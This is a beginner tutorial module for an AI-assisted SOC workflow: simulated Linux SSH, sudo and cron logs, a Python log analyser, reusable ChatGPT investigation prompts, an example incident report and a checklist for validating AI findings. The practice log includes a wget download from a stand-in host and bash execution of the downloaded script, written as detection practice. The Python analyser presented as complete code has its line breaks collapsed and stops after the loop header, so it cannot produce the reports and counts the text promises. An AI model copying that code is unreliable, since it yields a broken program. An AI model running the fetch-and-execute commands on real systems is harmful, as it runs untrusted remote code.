# **8: Hands-on Tasks for AI in Cybersecurity**



Complete practical project

Beginner-friendly



We will work through all five hands-on tasks as one connected SOC analyst project.

**Project name:** AI-Assisted SOC Investigation System

**Your role:** Junior SOC Analyst

**Scenario:** You are working in a Security Operations Centre (SOC). Your organisation's Linux server has generated suspicious activities, including repeated SSH login failures, a successful login, unusual sudo commands, a downloaded script, and a crontab modification.

Your job is to analyse the logs, use AI to investigate the threats, prepare an incident summary, and validate the AI's findings.

## **1. What you will build**

You will create a small SOC workflow using Python and ChatGPT.

**Security log collection**

Linux SSH, sudo, cron and authentication logs

**Python log analyser**

Reads logs and detects suspicious patterns

**AI investigation**

Uses investigation prompts to analyse findings

**Incident summary**

Produces a structured incident report

**Human validation (HITL)**

SOC analyst checks and approves the conclusions

Final SOC investigation

## **2. What each hands-on task will accomplish**

| Task                                     | Practical work                                         | Final result                    |
| ---------------------------------------- | ------------------------------------------------------ | ------------------------------- |
| 1. Build AI-assisted SOC workflows       | Build Python log analyser and connect its output to AI | Working SOC workflow            |
| 2. Create security investigation prompts | Write reusable SOC prompts                             | Investigation prompt collection |
| 3. Analyse security logs with AI         | Investigate suspicious log findings using AI           | Threat analysis                 |
| 4. Generate incident summaries           | Produce a professional incident report                 | Incident summary                |
| 5. Evaluate AI-generated findings        | Check accuracy, evidence and hallucinations            | Validated SOC findings          |

We will complete them in order. First, prepare the project.

# **Part A: Prepare your SOC environment**

## **Step 1. Check your system**

We will use:

- Windows 11
- Python
- PowerShell
- VS Code (optional)
- ChatGPT
- Sample Linux security logs

You do not need a paid tool or API.

Check Python:

```
python --version
```

If Python is installed, you should see a Python version.

## **Step 2. Create the project folders**

Open PowerShell and execute these commands one by one:

```
mkdir AI-Assisted-SOC
cd AI-Assisted-SOC

mkdir logs
mkdir reports
mkdir prompts
mkdir evidence

New-Item main.py -ItemType File
New-Item logs\auth.log -ItemType File
```

Your project structure should look like this:

```
AI-Assisted-SOC/
│
├── logs/
│   └── auth.log
│
├── reports/
│
├── prompts/
│
├── evidence/
│
└── main.py
```

**Purpose of each folder:**

| Folder/file | Purpose                       |
| ----------- | ----------------------------- |
| `logs`      | Stores security logs          |
| `reports`   | Stores generated reports      |
| `prompts`   | Stores reusable AI prompts    |
| `evidence`  | Stores investigation evidence |
| `main.py`   | Python log analysis program   |

## **Step 3. Add suspicious Linux security logs**

Open `logs/auth.log` and paste the following sample data.

These are simulated practice logs, not logs collected from a real server.

```

2026-12-08 02:14:03 sshd[4412]: Failed password for root from 203.0.113.45 port 51122
2026-12-08 02:14:05 sshd[4412]: Failed password for root from 203.0.113.45 port 51124
2026-12-08 02:14:07 sshd[4412]: Failed password for admin from 203.0.113.45 port 51130
2026-12-08 02:14:09 sshd[4412]: Failed password for ubuntu from 203.0.113.45 port 51136
2026-12-08 02:14:12 sshd[4412]: Failed password for deploy from 203.0.113.45 port 51140
2026-12-08 02:15:40 sshd[4419]: Accepted password for deploy from 203.0.113.45 port 51202
2026-12-08 02:16:02 sudo: deploy : COMMAND=/usr/bin/wget http://198.51.100.9/x.sh -O /tmp/x.sh
2026-12-08 02:16:09 sudo: deploy : COMMAND=/bin/bash /tmp/x.sh
2026-12-08 02:17:30 crontab[4501]: (deploy) REPLACE (deploy)
2026-12-08 02:18:11 sshd[4530]: Accepted publickey for backup from 10.0.0.12 port 40022

```

Save the file.

**What suspicious activities are present?**

1. Multiple failed SSH login attempts.
2. A successful SSH login after the failures.
3. A file downloaded using `wget`.
4. A downloaded script executed using Bash.
5. A crontab modification.

These activities deserve investigation. They do not, by themselves, prove that the server is compromised.

# **Part B: Task 1, Build an AI-Assisted SOC Workflow**

## **Step 4. Build the Python log analyser**

Open `main.py`, paste this complete code, and save it.

This version recognises common Linux SSH, sudo, cron and custom authentication log patterns.

```
import reimport jsonfrom pathlib import Pathfrom collections import Counter, defaultdictLOG_FILE = Path("logs/auth.log")REPORT_DIR = Path("reports")TEXT_REPORT = REPORT_DIR / "soc_report.txt"JSON_REPORT = REPORT_DIR / "findings.json"events = []alerts = []failed_by_ip = Counter()success_by_ip = Counter()targeted_users = defaultdict(set)print("=" * 60)print("              AI-ASSISTED SOC ANALYSER")print("=" * 60)# 1. Check the input fileif not LOG_FILE.exists():    print("ERROR: Log file not found:", LOG_FILE)    raise SystemExit(1)# 2. Define common log patternsfailed_pattern = re.compile(    r"Failed password for (?:invalid user )?(\S+) "    r"from ([\d.]+)")success_pattern = re.compile(    r"Accepted (password|publickey) for (\S+) "    r"from ([\d.]+)")invalid_pattern = re.compile(    r"Invalid user (\S+) from ([\d.]+)")sudo_pattern = re.compile(    r"sudo:\s*(\S+)\s*:.*?COMMAND=(.*)")cron_pattern = re.compile(    r"crontab.*?\(([^)]+)\)\s+REPLACE")custom_pattern = re.compile(    r"\b(FAILED|SUCCESS)\s+user=(\S+)\s+src_ip=([\d.]+)")# 3. Read and classify every log linewith LOG_FILE.open("r", encoding="utf-8", errors="replace") as file:    for line_number, raw_line in enumerate(file, start=1):        line = raw_line.strip()
```

## **Step 5. Run your Python program**

In PowerShell, make sure you are inside the project folder.

Run:

```
python main.py
```

Your expected event summary for the sample logs is:

# **10**

**Total logs analysed**

| Event type           | Expected count |
| -------------------- | -------------- |
| SSH failed login     | 5              |
| SSH successful login | 2              |
| Sudo command         | 2              |
| Cron modification    | 1              |
| **Total**            | **10**         |

**Expected alerts**

-

  HIGH

  &#x20;Possible brute-force activity.


-

  HIGH

  &#x20;Failed and successful login from the same IP.


-

  MEDIUM

  &#x20;Download command using `wget`.


-

  HIGH

  &#x20;Shell script execution.


-

  MEDIUM

  &#x20;Crontab modification.



The program should create two files:

```
reports/
│
├── soc_report.txt
└── findings.json
```

- `soc_report.txt`: readable SOC report.
- `findings.json`: structured findings that can be supplied to other tools.

**Important limitation:** This is a beginner rule-based analyser, not a complete Linux log parser or SIEM. It classifies only the patterns programmed into it. For example, the sample `sudo` lines do not provide a source IP, so their IP field will remain `Unknown`.

## **Step 6. Understand what you have built**

You have completed the first part of Task 1.

Your Python program:

1. Collects logs from a file.
2. Reads each log entry.
3. Classifies supported event types.
4. Detects configured suspicious patterns.
5. Generates findings.
6. Saves the investigation data.

At this stage, AI has not automatically connected to Python. We will use ChatGPT manually to investigate the generated findings. This is a simple human-in-the-loop AI-assisted workflow.

# **Part C: Task 2, Create Security Investigation Prompts**

A SOC analyst needs good prompts to instruct AI to investigate threats correctly.

We will create three reusable prompts.

## **Step 7. Create your prompt files**

In PowerShell:

```
New-Item prompts\threat_investigation.txt -ItemType File
New-Item prompts\log_analysis.txt -ItemType File
New-Item prompts\incident_summary.txt -ItemType File
```

## **Prompt 1: Threat investigation**

Paste this into `prompts/threat_investigation.txt`.

# SOC Threat Investigation Prompt

Act as an experienced SOC analyst.

Investigate the security findings provided below.

Tasks:

1. Identify suspicious activities.
2. Investigate repeated SSH login failures.
3. Check successful authentication after failed attempts.
4. Analyse suspicious sudo commands.
5. Investigate script execution.
6. Investigate crontab modification.
7. Identify possible attack techniques.
8. Recommend further investigation steps.
9. Suggest severity levels with reasons.

Rules:

- Use only the provided evidence.
- Separate confirmed facts from assumptions.
- Do not invent missing information.
- Do not claim compromise without proof.
- Do not recommend automatic blocking.

Security findings:

[PASTE FINDINGS HERE]

Output:

- Incident overview
- Observed evidence
- Suspicious behaviour
- Possible attack techniques
- Security risks
- Missing information
- Recommended actions
- Severity assessment

## **Prompt 2: Security log analysis**

Paste this into `prompts/log_analysis.txt`.

# SOC Security Log Analysis Prompt

Act as a Linux security log analyst.

Analyse the following security logs.

Tasks:

1. Identify the event type.
2. Identify usernames and source IP addresses where available.
3. Explain failed and successful login patterns.
4. Identify unusual commands.
5. Find suspicious file downloads or script execution.
6. Identify possible persistence activity.
7. Explain what additional logs are needed.

Rules:

- Do not invent information.
- Explain each finding in simple language.
- Distinguish normal events from suspicious events.
- Do not assume that suspicious activity means a confirmed attack.

Security logs:

[PASTE LOGS HERE]

Provide the results in a structured table.

## **Prompt 3: Incident summary**

Paste this into `prompts/incident_summary.txt`.

# SOC Incident Summary Prompt

Act as a professional SOC analyst.

Prepare an incident summary using the investigation evidence below.

Include:

1. Incident title
2. Incident description
3. Detection source
4. Affected user or account
5. Source IP address
6. Timeline of observed activities
7. Confirmed evidence
8. Possible security impact
9. Severity and justification
10. Recommended response actions
11. Missing evidence
12. Final analyst conclusion

Rules:

- Use only the evidence supplied.
- Do not claim compromise without proof.
- Separate facts from assumptions.
- Keep the report professional and clear.

Investigation findings:

[PASTE INVESTIGATION FINDINGS HERE]

## **Step 8. Understand prompt engineering**

A good security prompt should contain:

| Element     | Meaning               | Example                           |
| ----------- | --------------------- | --------------------------------- |
| Role        | Who AI should act as  | SOC analyst                       |
| Context     | What is happening     | Suspicious Linux login activity   |
| Task        | What AI must do       | Investigate brute-force behaviour |
| Constraints | What AI must avoid    | Do not invent evidence            |
| Output      | How AI should respond | Incident report                   |

This is the R-C-T-C-O prompt structure you learned earlier.

# **Part D: Task 3, Analyse Security Logs with AI**

Now you will act as a SOC analyst and use AI to investigate the Python findings.

## **Step 9. Open the generated report**

Open this file:

```
reports/soc_report.txt
```

Copy its contents.

You can also open `findings.json` to see the structured event data.

## **Step 10. Give the findings to ChatGPT**

1. Open ChatGPT.
2. Copy the Threat Investigation Prompt from Step 7.
3. Replace `[PASTE FINDINGS HERE]` with the contents of your report.
4. Submit the prompt.
5. Read the investigation results.

## **Step 11. Understand what AI should investigate**

For your sample logs, AI should investigate these five areas:

**Investigation 1: Repeated SSH failures**

Five failed login attempts came from `203.0.113.45`.

Question: Could this indicate password guessing or brute-force behaviour?

**Investigation 2: Successful SSH login**

The `deploy` account successfully logged in from the same IP after the failures.

Question: Was the login authorised? What happened after authentication?

**Investigation 3: Download command**

The `deploy` user executed a `wget` command to download `x.sh`.

Question: What is the downloaded file? Is it trusted?

**Investigation 4: Script execution**

The downloaded script was executed using Bash.

Question: What does the script contain? What changes did it make?

**Investigation 5: Cron modification**

The `deploy` user's crontab was replaced.

Question: Was a scheduled task added or modified? What does it execute?

## **Step 12. Understand possible MITRE ATT&CK mappings**

Ask AI to suggest relevant MITRE ATT&CK techniques, then verify the mapping against the official descriptions.

| Observed behaviour         | Possible technique           |
| -------------------------- | ---------------------------- |
| Multiple password attempts | T1110, Brute Force           |
| SSH remote login           | T1021.004, SSH               |
| Downloading a script       | T1105, Ingress Tool Transfer |
| Crontab activity           | T1053.003, Cron              |

These are possible mappings based on observed behaviour. A log entry does not automatically prove that a technique was used maliciously.

Official reference: [MITRE ATT&CK knowledge base](https://attack.mitre.org/?utm_source=chatgpt.com).

## **Step 13. Save the AI investigation**

Create a file:

```
New-Item evidence\ai_investigation.txt -ItemType File
```

Copy the AI response into:

```
evidence/ai_investigation.txt
```

This gives you a record of what AI concluded.

# **Part E: Task 4, Generate Incident Summaries**

An incident summary is a short, structured explanation of a security incident.

A SOC analyst prepares it so that another analyst, security manager, or incident response team can understand what happened.

## **Step 14. Generate an incident summary using AI**

Open ChatGPT and paste the Incident Summary Prompt from Step 7.

Replace:

```
[PASTE INVESTIGATION FINDINGS HERE]
```

with your AI investigation results.

Ask ChatGPT to generate the report.

## **Step 15. Example of the expected incident summary**

The following is an illustrative report based on your practice logs.

**SOC INCIDENT REPORT**

Provisional

## **Possible SSH Brute-Force Activity and Suspicious Commands**

**1. Incident overview**

Multiple SSH authentication failures were recorded from one source IP, followed by a successful login to the `deploy` account.

**2. Observed evidence**

- Five failed SSH password attempts.
- One successful password login from the same source IP.
- A `wget` command downloading a shell script.
- Execution of the downloaded script.
- A crontab modification by the `deploy` user.

**3. Source IP**

`203.0.113.45`

**4. Affected account**

`deploy`

**5. Possible security impact**

Possible unauthorised access, execution of an untrusted script, or persistence through a scheduled task.

**6. Severity**

High priority for investigation

Justification: The combination of repeated authentication failures, subsequent successful authentication, script download and execution, and scheduled-task modification warrants urgent investigation. This is a provisional assessment, not confirmation of compromise.

**7. Recommended actions**

1. Verify whether the `deploy` login was authorised.
2. Review SSH authentication records and session details.
3. Inspect `/tmp/x.sh` safely in an isolated environment.
4. Review the current and historical crontab entries.
5. Examine process execution and network activity.
6. Follow the organisation's incident response procedure.

**8. Final conclusion**

Suspicious activity was observed and requires further investigation. The available logs alone cannot confirm whether the server was compromised.

## **Step 16. Save your incident report**

Create the file:

```
New-Item reports\incident_summary.txt -ItemType File
```

Copy the generated incident summary into:

```
reports/incident_summary.txt
```

Now you have:

- Python-generated SOC report.
- AI investigation.
- AI-generated incident summary.

# **Part F: Task 5, Evaluate AI-Generated Findings**

This is one of the most important responsibilities of a SOC analyst.

**Never accept every AI-generated finding without checking the evidence.**

AI can misunderstand logs, invent details, exaggerate severity, or make incorrect MITRE ATT&CK mappings.

Your job is to validate its output.

## **Step 17. Use this AI evaluation prompt**

# SOC AI Finding Validation Prompt

Act as a senior SOC analyst reviewing an AI-generated security investigation.

Evaluate the following AI findings against the original security evidence.

Check:

1. Is every finding supported by the logs?
2. Are the usernames and IP addresses correct?
3. Are the failed login counts correct?
4. Are successful login events interpreted correctly?
5. Are suspicious commands accurately described?
6. Are MITRE ATT&CK mappings relevant?
7. Are there any invented details?
8. Are there unsupported claims of compromise?
9. Is the severity justified?
10. Are the recommendations appropriate?

For each finding, classify it as:

- VALID: Supported by the evidence.
- PARTIALLY VALID: Some evidence supports it, but more context is needed.
- INVALID: Contradicted by the evidence or unsupported.

Do not invent evidence.

Original security report:

[PASTE PYTHON REPORT HERE]

AI investigation:

[PASTE AI INVESTIGATION HERE]

Return a validation table with:\
Finding | Evidence | Validation status | Explanation | Required correction

## **Step 18. Perform human validation**

Use this checklist to check the AI response yourself.

**SOC validation checklist**

0/10 completed

AI identified five failed SSH attempts correctly.

AI identified the successful deploy login correctly.

AI identified the wget download command correctly.

AI identified the Bash script execution correctly.

AI identified the crontab modification correctly.

AI did not claim confirmed compromise without evidence.

AI did not invent file contents or attacker identity.

AI used appropriate MITRE ATT&CK mappings.

AI provided reasonable investigation recommendations.

I checked the AI findings against the original logs.

## **Step 19. Understand the difference between AI and human decisions**

| AI responsibility           | Human SOC analyst responsibility           |
| --------------------------- | ------------------------------------------ |
| Detect patterns             | Verify the original logs                   |
| Explain suspicious activity | Decide whether the explanation is accurate |
| Suggest MITRE techniques    | Validate the technique mapping             |
| Recommend severity          | Approve the incident priority              |
| Generate incident report    | Review and finalise the report             |
| Suggest response actions    | Authorise appropriate actions              |

This is **HITL (Human-in-the-Loop)** in action.

# **Part G: Final SOC Project Structure**

## **Step 20. Check all your project files**

After completing all five tasks, your folder should look like this:

```
AI-Assisted-SOC/
│
├── logs/
│   └── auth.log
│
├── prompts/
│   ├── threat_investigation.txt
│   ├── log_analysis.txt
│   └── incident_summary.txt
│
├── reports/
│   ├── soc_report.txt
│   ├── findings.json
│   └── incident_summary.txt
│
├── evidence/
│   └── ai_investigation.txt
│
└── main.py
```

## **Step 21. Execute your complete practical**

Follow this order whenever you want to perform a SOC investigation:

1. **Collect security logs**

   Add suspicious logs to `logs/auth.log`.
2. **Run Python analysis**

   Execute `python main.py`.
3. **Review the Python findings**

   Open `reports/soc_report.txt` and `reports/findings.json`.
4. **Investigate using AI**

   Paste the findings into your threat investigation prompt.
5. **Analyse suspicious behaviour**

   Ask AI to investigate possible attack techniques and security risks.
6. **Generate an incident summary**

   Use the incident summary prompt.
7. **Evaluate AI findings**

   Compare the AI response with the original logs.
8. **Finalise the report**

   Correct unsupported conclusions and save the validated report.

## **Part H: Additional practical challenges**

After the first investigation works, try these exercises to improve your SOC skills.

| Challenge   | What to change or test                    |
| ----------- | ----------------------------------------- |
| Challenge 1 | Add 10 failed SSH attempts from one IP    |
| Challenge 2 | Add an invalid username login             |
| Challenge 3 | Add successful login from a different IP  |
| Challenge 4 | Add a suspicious `curl` command           |
| Challenge 5 | Add another crontab modification          |
| Challenge 6 | Add normal SSH login activity             |
| Challenge 7 | Ask AI to compare two different incidents |

For every challenge, run Python again, review the findings, and check whether AI correctly understands the new evidence.

**Important:** The current Python analyser supports only the log formats and suspicious patterns we programmed. Windows Event Logs, Apache/Nginx, firewall logs and AWS CloudTrail need their own parsers. Never paste real organisational logs into an external AI service unless your organisation permits it and sensitive information has been protected.

# **Final practical assessment**

Use this checklist to confirm that you have completed Module 8.

## **Module 8 completion tracker**

# **0%**

0 of 10 practical requirements completed

Created the AI-Assisted-SOC project folder.

Collected and stored suspicious Linux logs.

Built and executed the Python log analyser.

Generated a security report and JSON findings.

Created reusable security investigation prompts.

Used AI to analyse suspicious security logs.

Identified possible attack techniques using MITRE ATT&CK.

Generated an incident summary.

Evaluated AI-generated findings.

Validated the final report as a human SOC analyst.

## **What you will be able to demonstrate in an interview**

After completing this practical, you should be able to explain:

1. How to build a basic AI-assisted SOC workflow using Python.
2. How to detect suspicious login and system activities from Linux logs.
3. How to use prompt engineering for threat investigation.
4. How AI can assist in analysing security events.
5. How to generate structured incident reports.
6. How to evaluate AI hallucinations and false conclusions.
7. Why human validation is important in security operations.

**Your final project description:**

> I developed a beginner-level AI-Assisted SOC Investigation System using Python and ChatGPT. It analyses Linux security logs, detects suspicious activities such as repeated SSH failures, successful logins, suspicious commands and cron modifications, and generates structured security findings. I then use AI prompts to investigate possible threats, generate incident summaries and evaluate the findings through human validation.

**My recommendation:** Complete Task 1 first and make sure `main.py` successfully generates both reports. Then move to Tasks 2, 3, 4 and 5. Building and testing the workflow is more valuable than simply collecting the code.
